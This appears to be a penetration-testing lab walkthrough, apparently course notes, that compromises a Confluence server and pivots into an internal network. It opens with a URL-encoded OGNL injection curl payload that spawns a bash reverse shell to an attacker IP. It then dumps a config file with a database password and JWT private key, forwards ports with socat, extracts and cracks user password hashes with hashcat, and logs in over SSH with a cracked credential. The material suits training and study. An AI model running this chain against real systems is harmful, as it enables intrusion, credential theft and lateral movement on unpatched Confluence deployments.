### Rapid7 Payload:

`curl http://192.168.126.63:8090/%24%7Bnew%20javax.script.ScriptEngineManager%28%29.getEngineByName%28%22nashorn%22%29.eval%28%22new%20java.lang.ProcessBuilder%28%29.command%28%27bash%27%2C%27-c%27%2C%27bash%20-i%20%3E%26%20/dev/tcp/192.168.45.189/4444%200%3E%261%27%29.start%28%29%22%29%7D/
`

Use [CyberChef](https://gchq.github.io/CyberChef/) to URL decode the curl command above.

Run Netcat listener on Kali machine:

`nc -nvlp 4444`

Run the curl payload and get a reverse shell:

confluence@confluence01:/opt/atlassian/confluence/bin$ id
id
uid=1001(confluence) gid=1001(confluence) groups=1001(confluence)

Enumerate the confluence installation directory and find any configuration file like the one below.

[Confluence Home and other important directories](https://confluence.atlassian.com/doc/confluence-home-and-other-important-directories-590259707.html)

`confluence@confluence01:/opt/atlassian/confluence/bin$ cat /var/atlassian/application-data/confluence/confluence.cfg.xml
<sian/application-data/confluence/confluence.cfg.xml   
<?xml version="1.0" encoding="UTF-8"?>

<confluence-configuration>
  <setupStep>complete</setupStep>
  <setupType>custom</setupType>
  <buildNumber>8703</buildNumber>
  <properties>
    <property name="access.mode">READ_WRITE</property>
    <property name="admin.ui.allow.daily.backup.custom.location">false</property>
    <property name="admin.ui.allow.manual.backup.download">false</property>
    <property name="admin.ui.allow.site.support.email">false</property>
    <property name="atlassian.license.message">AAABmQ0ODAoPeNqFkk9vozAQxe/+FEi9dA9EBtr8kywtNaRNC2RbklV2lYtLJsEqMalt0tJPvwYSR a206s2esea99xtfTCS3UthbeGQ51+Nrb4w9iwZzy8Wui16g/g1S8VIQp4/xAA89z0G0FJplOmE7I FxokIIVPS7WldKSg/q53TFe9LJyh7JSbHrmKT8A0bIC9KuSWc4UBEwDaSRsPLIdjCKegVAQvu+5r M9NBzfNo14Ym7HfCKYgDyCnAblZ3l/ZD4M/V7Z7M5nbibNYoKITuWMqJzF9o5NJ9vE33eZ9z10WO l/Et4/35WOcCD9f+/mTfxtFs7eiXr6M+neDh3ALrzVdy0AJf0VWpAtnvDIKjacuYFo9q0zyvW6Yt RXj2rQFE9l/4rVzkmr3DHK2WSjDm9hOV001k83oDSsUnCCZdNE0SMPEjpyhWcnQGyJzI58rM7llg ivWGpkeoSEqoa185d+qHefP6z20u6WzOA6f6NSPTuhOn8FFAZxjmv1sigpMQOuy4WF1QH6sxlZ4Y EXVKqLzsePyD3Bw00kwLAIUD/v++WJ60P9dkGxYvI4p+h+Ka3sCFBvxkCWPaetLPFx1y3nbjsiLk awEX02jn</property>
    <property name="attachments.dir">${confluenceHome}/attachments</property>
    <property name="confluence.setup.server.id">BXJ4-K7Y4-2BFT-N1UU</property>
    <property name="confluence.webapp.context.path"></property>
    <property name="hibernate.c3p0.acquire_increment">1</property>
    <property name="hibernate.c3p0.idle_test_period">100</property>
    <property name="hibernate.c3p0.max_size">60</property>
    <property name="hibernate.c3p0.max_statements">0</property>
    <property name="hibernate.c3p0.min_size">20</property>
    <property name="hibernate.c3p0.timeout">30</property>
    <property name="hibernate.c3p0.validate">true</property>
    <property name="hibernate.connection.driver_class">org.postgresql.Driver</property>
    <property name="hibernate.connection.isolation">2</property>
    <property name="hibernate.connection.password">D@t4basePassw0rd!</property>
    <property name="hibernate.connection.url">jdbc:postgresql://10.4.126.215:5432/confluence</property>
    <property name="hibernate.connection.username">postgres</property>
    <property name="hibernate.database.lower_non_ascii_supported">true</property>
    <property name="hibernate.dialect">com.atlassian.confluence.impl.hibernate.dialect.PostgreSQLDialect</property>
    <property name="hibernate.setup">true</property>
    <property name="jwt.private.key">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</property>
    <property name="jwt.public.key">MIIBojANBgkqhkiG9w0BAQEFAAOCAY8AMIIBigKCAYEAnLM8hAlwhDjo4NF08TvomjBewWkWdoTPXc4uWdxfT1RhBN+dFYoTFsfuRJv30uuBjOVnVkAIkUwFfwUjXr4LOXlyYkKThvjO7pSrwxrOfZKk0OS0vfX2bRzgXHoUtL8/gWLsNzSDxt7EtDRRU1g2jqAeYYBAxSMvpYLFuQHN4ebuNrzyTpZBJoKkIJBOIUcHDuWerYBJYXPE/VicL79NGSklUr1aPjvuVZy6Vjo3u+G0PP2Osa1Zpawt2FZ03thseOjD7d0oKvmz2clAXAAWJDB4ZEPMzNBKm3AsBb/bv89iFAgSLJ1GU+zpTxq38KNvGdGqrqh68LwLXqWe3NOD5fteOgQIlHOI+zO37TdXowZGk2hLzgaQNfzbYEefd8AXF1XbIRhO+6Ewvfgzf5J5iUxxm3+GKzUj4e7rusJfegT3L9Xu/GBHh8kQ/dEYyjOY3RVzw1GYkUr4FSOyHY5to6ReZ4BB6jAycPTM82GwpDTUXvY3xEV01jCCcSoLY5gzAgMBAAE=</property>
    <property name="lucene.index.dir">${localHome}/index</property>
    <property name="synchrony.encryption.disabled">true</property>
    <property name="synchrony.proxy.enabled">true</property>
    <property name="webwork.multipart.saveDir">${localHome}/temp</property>
  </properties>
</confluence-configuration>
`

From the output above, there are stored psql credentials. This can be used for psql connection from our Kali machine.

<-----SNIPPET----->
###     <property name="hibernate.connection.password">D@t4basePassw0rd!</property>
###     <property name="hibernate.connection.url">jdbc:postgresql://10.4.126.215:5432/confluence</property>
###     <property name="hibernate.connection.username">postgres</property>
<-----SNIPPET----->

Enumerating the network interfaces, there is an interface to another network where the psql DB is running:

`confluence@confluence01:/opt/atlassian/confluence/bin$ ip addr
ip addr
1: lo: <LOOPBACK,UP,LOWER_UP> mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000
    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
    inet 127.0.0.1/8 scope host lo
       valid_lft forever preferred_lft forever
    inet6 ::1/128 scope host 
       valid_lft forever preferred_lft forever
4: ens192: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc mq state UP group default qlen 1000
    link/ether 00:50:56:bf:b2:e1 brd ff:ff:ff:ff:ff:ff
    inet 192.168.126.63/24 brd 192.168.126.255 scope global ens192
       valid_lft forever preferred_lft forever
5: ens224: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc mq state UP group default qlen 1000
    link/ether 00:50:56:bf:bc:06 brd ff:ff:ff:ff:ff:ff
    inet 10.4.126.63/24 brd 10.4.126.255 scope global ens224
       valid_lft forever preferred_lft forever
`

Establish a Socat port forwarding on the confluence server since Socat is installed.

confluence@confluence01:/opt/atlassian/confluence/bin$ dpkg -l | grep -i socat   
dpkg: warning: failed to open configuration file '/root/.dpkg.cfg' for reading: Permission denied
ii  socat                                 1.7.3.3-2                         amd64        multipurpose relay for bidirectional data transfer


`confluence@confluence01:/opt/atlassian/confluence/bin$ socat -ddd TCP-LISTEN:2345,fork TCP:10.4.126.215:5432
<cat -ddd TCP-LISTEN:2345,fork TCP:10.4.126.215:5432   
2025/03/01 17:22:46 socat[3923] I socat by Gerhard Rieger and contributors - see www.dest-unreach.org
2025/03/01 17:22:46 socat[3923] I This product includes software developed by the OpenSSL Project for use in the OpenSSL Toolkit. (http://www.openssl.org/)
2025/03/01 17:22:46 socat[3923] I This product includes software written by Tim Hudson (tjh@cryptsoft.com)
2025/03/01 17:22:46 socat[3923] I setting option "fork" to 1
2025/03/01 17:22:46 socat[3923] I socket(2, 1, 6) -> 5
2025/03/01 17:22:46 socat[3923] I starting accept loop
2025/03/01 17:22:46 socat[3923] N listening on AF=2 0.0.0.0:2345
`

Test the connectivity from Kali machine using curl:

curl 192.168.126.63:2345

Success:

`
┌──(jigs㉿kali)-[~]
└─$ curl -v 192.168.126.63:2345
*   Trying 192.168.126.63:2345...
* Connected to 192.168.126.63 (192.168.126.63) port 2345
* using HTTP/1.x
> GET / HTTP/1.1
> Host: 192.168.126.63:2345
> User-Agent: curl/8.11.1
> Accept: */*
> 
* Request completely sent off
* Empty reply from server
* shutting down connection #0
curl: (52) Empty reply from server`

Connect to the confluence server using psql command with the psql credentials identified earlier:

`└─$ psql -h 192.168.126.63 -p 2345 -U postgres
Password for user postgres: 
psql (17.2 (Debian 17.2-1), server 12.12 (Ubuntu 12.12-0ubuntu0.20.04.1))
SSL connection (protocol: TLSv1.3, cipher: TLS_AES_256_GCM_SHA384, compression: off, ALPN: none)
Type "help" for help.

postgres=#
`

List all databases:

`postgres-# \l
                                                      List of databases
    Name    |  Owner   | Encoding | Locale Provider |   Collate   |    Ctype    | Locale | ICU Rules |   Access privileges   
------------+----------+----------+-----------------+-------------+-------------+--------+-----------+-----------------------
 confluence | postgres | UTF8     | libc            | en_US.UTF-8 | en_US.UTF-8 |        |           | 
 postgres   | postgres | UTF8     | libc            | en_US.UTF-8 | en_US.UTF-8 |        |           | 
 template0  | postgres | UTF8     | libc            | en_US.UTF-8 | en_US.UTF-8 |        |           | =c/postgres          +
            |          |          |                 |             |             |        |           | postgres=CTc/postgres
 template1  | postgres | UTF8     | libc            | en_US.UTF-8 | en_US.UTF-8 |        |           | =c/postgres          +
            |          |          |                 |             |             |        |           | postgres=CTc/postgres
(4 rows)

postgres-# 
`

Select the confluence database and enumerate:

`postgres-# \c confluence
psql (17.2 (Debian 17.2-1), server 12.12 (Ubuntu 12.12-0ubuntu0.20.04.1))
SSL connection (protocol: TLSv1.3, cipher: TLS_AES_256_GCM_SHA384, compression: off, ALPN: none)
You are now connected to database "confluence" as user "postgres".
confluence-# 
`

[Confluence Database documentation](https://confluence.atlassian.com/doc/confluence-data-model-127369837.html)

`confluence=# select * from cwd_user;

id   |   user_name    | lower_user_name | active |      created_date       |      updated_date       | first_name | lower_first_name |   last_name   | lower_last_name |      display_name      |   lower_display_name   |           email_address            |        lower_email_address         |             external_id              | directory_id |                                credential                                 
--------+----------------+-----------------+--------+-------------------------+-------------------------+------------+------------------+---------------+-----------------+------------------------+------------------------+------------------------------------+------------------------------------+--------------------------------------+--------------+---------------------------------------------------------------------------
 229377 | admin          | admin           | T      | 2022-09-09 21:10:26.365 | 2022-09-09 21:10:26.365 | Alice      | alice            | Admin         | admin           | Alice Admin            | alice admin            | alice@industries.internal          | alice@industries.internal          | d9da2333-8bd1-4a8e-82d3-0613aead5d22 |        98305 | {PKCS5S2}3vfgC35A7Gnrxlzbvp32yM8zXvdE8U8bxS9bkP+3aS3rnSJxz4bJ6wqtE8d95ejA
 229378 | trouble        | trouble         | T      | 2022-09-09 21:13:04.598 | 2022-09-09 21:13:04.598 |            |                  | Trouble       | trouble         | Trouble                | trouble                | trouble@industries.internal        | trouble@industries.internal        | 84bcf8cf-618d-4bec-b5c0-1b4a21fbcd6b |        98305 | {PKCS5S2}tnbti4h38VDOh0xPrBHr7JBYjev7wws+ETHL1YyjSpIWVUz+66zXwDvbBJkJz342
 229379 | happiness      | happiness       | T      | 2022-09-09 21:13:35.831 | 2022-09-09 21:13:35.831 |            |                  | Happiness     | happiness       | Happiness              | happiness              | happiness@industries.internal      | happiness@industries.internal      | 8b9c660a-cfee-48ac-8214-737df1786dd2 |        98305 | {PKCS5S2}1hCLEv054BGYa9QkCAZKSmotKb4d8WbuDc/gGxHngs0cL3+fJ4OmCt6+fUM6HYlc
 229380 | hr_admin       | hr_admin        | T      | 2022-09-09 21:13:58.548 | 2022-09-09 21:13:58.548 | HR         | hr               | Admin         | admin           | HR Admin               | hr admin               | hr_admin@industries.internal       | hr_admin@industries.internal       | 0d31acb5-ba51-4725-ae64-ae7f5d51becc |        98305 | {PKCS5S2}aBZZw3HfmgYN3Dzg/Pg7GjagLdo+eRg+0JCCVId/KyNT4oVlNbhWPJtJNazs4F5R
 229381 | database_admin | database_admin  | T      | 2022-09-09 21:14:22.459 | 2022-09-09 21:14:22.459 | Database   | database         | Admin Account | admin account   | Database Admin Account | database admin account | database_admin@industries.internal | database_admin@industries.internal | 93d97033-f7d4-4a3c-80f4-55cc5faf03c7 |        98305 | {PKCS5S2}ueMu+nTGBtfeGXGBlXXFcJLdSF4uVHkZxMQ1Bst8wm3uhZcDs56a2ProZiSOk2hv
 229382 | rdp_admin      | rdp_admin       | T      | 2022-09-09 21:14:46.153 | 2022-09-09 21:14:46.153 | RDP        | rdp              | Admin         | admin           | RDP Admin              | rdp admin              | rdp_admin@industries.internal      | rdp_admin@industries.internal      | a8f8d9b5-dfcb-480b-b461-8efce939294c |        98305 | {PKCS5S2}vCcYx3LxTYB2KH2Sq4wLNLdAcS+4lX/yTQrvBJngifUEXcnIUHEwW0YnOe86W8tP
(6 rows)

(END)


confluence=# select credential from cwd_user;
                                credential                                 
---------------------------------------------------------------------------
 {PKCS5S2}3vfgC35A7Gnrxlzbvp32yM8zXvdE8U8bxS9bkP+3aS3rnSJxz4bJ6wqtE8d95ejA
 {PKCS5S2}tnbti4h38VDOh0xPrBHr7JBYjev7wws+ETHL1YyjSpIWVUz+66zXwDvbBJkJz342
 {PKCS5S2}1hCLEv054BGYa9QkCAZKSmotKb4d8WbuDc/gGxHngs0cL3+fJ4OmCt6+fUM6HYlc
 {PKCS5S2}aBZZw3HfmgYN3Dzg/Pg7GjagLdo+eRg+0JCCVId/KyNT4oVlNbhWPJtJNazs4F5R
 {PKCS5S2}ueMu+nTGBtfeGXGBlXXFcJLdSF4uVHkZxMQ1Bst8wm3uhZcDs56a2ProZiSOk2hv
 {PKCS5S2}vCcYx3LxTYB2KH2Sq4wLNLdAcS+4lX/yTQrvBJngifUEXcnIUHEwW0YnOe86W8tP
(6 rows)
`

There are stored hashed user passwords. Try cracking them using John.

The [Hashcat mode number](https://hashcat.net/wiki/doku.php?id=example_hashes) for Atlassian (PBKDF2-HMAC-SHA1) hashes is 12001, so we can pass that to the -m mode flag. After copying the hashes into a file called confluence_hashes.txt, we'll pass this as the first positional argument. We can then pass the fastrack.txt password list that's built into Kali as the final positional argument.

`hashcat -m 12001 confluence_hashes.txt /usr/share/wordlists/fasttrack.txt`

`┌──(jigs㉿kali)-[~/PEN-200]`
`└─$ hashcat -m 12001 confluence_hashes.txt /usr/share/wordlists/fasttrack.txt`
`hashcat (v6.2.6) starting`

`OpenCL API (OpenCL 3.0 PoCL 6.0+debian  Linux, None+Asserts, RELOC, LLVM 17.0.6, SLEEF, DISTRO, POCL_DEBUG) - Platform #1 [The pocl project]`
`============================================================================================================================================`
`* Device #1: cpu-penryn-Intel(R) Xeon(R) Gold 6154 CPU @ 3.00GHz, 5222/10508 MB (2048 MB allocatable), 2MCU`

`Minimum password length supported by kernel: 0`
`Maximum password length supported by kernel: 256`

`Hashes: 6 digests; 6 unique digests, 6 unique salts`
`Bitmaps: 16 bits, 65536 entries, 0x0000ffff mask, 262144 bytes, 5/13 rotates`
`Rules: 1`

`Optimizers applied:`
`* Zero-Byte`
`* Slow-Hash-SIMD-LOOP`

`Watchdog: Temperature abort trigger set to 90c`

`Host memory required for this attack: 0 MB`

`Dictionary cache built:`
`* Filename..: /usr/share/wordlists/fasttrack.txt`
`* Passwords.: 262`
`* Bytes.....: 2430`
`* Keyspace..: 262`
`* Runtime...: 0 secs`

`{PKCS5S2}aBZZw3HfmgYN3Dzg/Pg7GjagLdo+eRg+0JCCVId/KyNT4oVlNbhWPJtJNazs4F5R:Welcome1234`
`{PKCS5S2}vCcYx3LxTYB2KH2Sq4wLNLdAcS+4lX/yTQrvBJngifUEXcnIUHEwW0YnOe86W8tP:P@ssw0rd!`
`{PKCS5S2}ueMu+nTGBtfeGXGBlXXFcJLdSF4uVHkZxMQ1Bst8wm3uhZcDs56a2ProZiSOk2hv:sqlpass123`
`Approaching final keyspace - workload adjusted.           `

                                                          
`Session..........: hashcat`
`Status...........: Exhausted`
`Hash.Mode........: 12001 (Atlassian (PBKDF2-HMAC-SHA1))`
`Hash.Target......: confluence_hashes.txt`
`Time.Started.....: Sat Mar  1 10:48:56 2025 (1 sec)`
`Time.Estimated...: Sat Mar  1 10:48:57 2025 (0 secs)`
`Kernel.Feature...: Pure Kernel`
`Guess.Base.......: File (/usr/share/wordlists/fasttrack.txt)`
`Guess.Queue......: 1/1 (100.00%)`
`Speed.#1.........:     1137 H/s (10.46ms) @ Accel:128 Loops:1024 Thr:1 Vec:4`
`Recovered........: 3/6 (50.00%) Digests (total), 3/6 (50.00%) Digests (new), 3/6 (50.00%) Salts`
`Progress.........: 1572/1572 (100.00%)`
`Rejected.........: 0/1572 (0.00%)`
`Restore.Point....: 262/262 (100.00%)`
`Restore.Sub.#1...: Salt:5 Amplifier:0-1 Iteration:9216-9999`
`Candidate.Engine.: Device Generator`
`Candidates.#1....: letmein -> starwars`
`Hardware.Mon.#1..: Util: 81%`

`Started: Sat Mar  1 10:48:11 2025`
`Stopped: Sat Mar  1 10:48:59 2025`

Password policy appears to not be that strong and were cracked successfully.

Test if these credentials can be used for SSH.

Setup a socat connection for SSH via 2222 and port forward to psql server on port 22:

Test SSH connection from confluence server to psql server -> Success:

`confluence@confluence01:/opt/atlassian/confluence/bin$ curl -v 10.4.126.215:22      
<t/atlassian/confluence/bin$ curl -v 10.4.126.215:22   
*   Trying 10.4.126.215:22...
* TCP_NODELAY set
  % Total    % Received % Xferd  Average Speed   Time    Time     Time  Current
                                 Dload  Upload   Total   Spent    Left  Speed
  0     0    0     0    0     0      0      0 --:--:-- --:--:-- --:--:--     0* Connected to 10.4.126.215 (10.4.126.215) port 22 (#0)
> GET / HTTP/1.1
> Host: 10.4.126.215:22
> User-Agent: curl/7.68.0
> Accept: */*
> 
* Received HTTP/0.9 when not allowed

  0     0    0     0    0     0      0      0 --:--:-- --:--:-- --:--:--     0
* Closing connection 0
curl: (1) Received HTTP/0.9 when not allowed
`

Test SSH connection to the new port 2222 from Kali to confluence -> Success:

`┌──(jigs㉿kali)-[~/PEN-200]
└─$ curl -v 192.168.126.63:2222
*   Trying 192.168.126.63:2222...
* Connected to 192.168.126.63 (192.168.126.63) port 2222
* using HTTP/1.x
> GET / HTTP/1.1
> Host: 192.168.126.63:2222
> User-Agent: curl/8.11.1
> Accept: */*
> 
* Request completely sent off
* Received HTTP/0.9 when not allowed
* closing connection #0
curl: (1) Received HTTP/0.9 when not allowed
`

SSH to using the database_admin credentials -> Success:

`┌──(jigs㉿kali)-[~/PEN-200]`
`└─$ ssh database_admin@192.168.126.63 -p 2222`
`The authenticity of host '[192.168.126.63]:2222 ([192.168.126.63]:2222)' can't be established.`
`ED25519 key fingerprint is SHA256:oPdvAJ7Txfp9xOUIqtVL/5lFO+4RY5XiHvVrZuisbfg.`
`This key is not known by any other names.`
`Are you sure you want to continue connecting (yes/no/[fingerprint])? yes`
`Warning: Permanently added '[192.168.126.63]:2222' (ED25519) to the list of known hosts.`
`database_admin@192.168.126.63's password: `
`Welcome to Ubuntu 20.04.5 LTS (GNU/Linux 5.4.0-125-generic x86_64)`

 `* Documentation:  https://help.ubuntu.com`
 `* Management:     https://landscape.canonical.com`
 `* Support:        https://ubuntu.com/advantage`

  `System information as of Sat 01 Mar 2025 06:03:29 PM UTC`

  `System load:  0.0               Processes:               234`
  `Usage of /:   80.5% of 6.79GB   Users logged in:         0`
  `Memory usage: 15%               IPv4 address for ens192: 10.4.126.215`
  `Swap usage:   0%                IPv4 address for ens224: 172.16.126.254`


`0 updates can be applied immediately.`


`The list of available updates is more than a week old.`
`To check for new updates run: sudo apt update`

`Last login: Thu Feb 16 21:49:42 2023 from 10.4.50.63`

